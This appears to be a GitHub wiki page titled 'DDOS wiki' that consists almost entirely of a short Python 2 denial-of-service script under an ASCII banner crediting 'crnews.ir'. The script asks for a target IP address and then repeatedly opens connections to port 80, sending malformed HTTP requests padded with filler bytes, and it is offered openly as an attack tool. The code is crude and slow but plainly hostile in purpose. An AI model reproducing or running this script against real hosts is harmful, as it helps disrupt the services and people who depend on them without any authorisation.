Welcome to the DDOS wiki!
from socket import *
import time
import colorama 
print colorama.Fore.GREEN,"""



              ___.                                              
  ____ ___.__.\_ |__   ___________    ____   ______  _  ________
_/ ___<   |  | | __ \_/ __ \_  __ \  /    \_/ __ \ \/ \/ /  ___/
\  \___\___  | | \_\ \  ___/|  | \/ |   |  \  ___/\     /\___ \ 
 \___  > ____| |___  /\___  >__|    |___|  /\___  >\/\_//____  >
     \/\/          \/     \/             \/     \/           \/ 
        crnews.ir



"""
u = raw_input("Enter the ip = ")

p = 0
for i in range(1,1000):
	s = socket(AF_INET , SOCK_STREAM)
	s.connect((u , 80))
	pack = "A"*100
	s.send("GET / HTTP 1.1\r\n"+pack)
	p = p+1
	print "Send pack:) ",p
	time.sleep(2)


s.close()
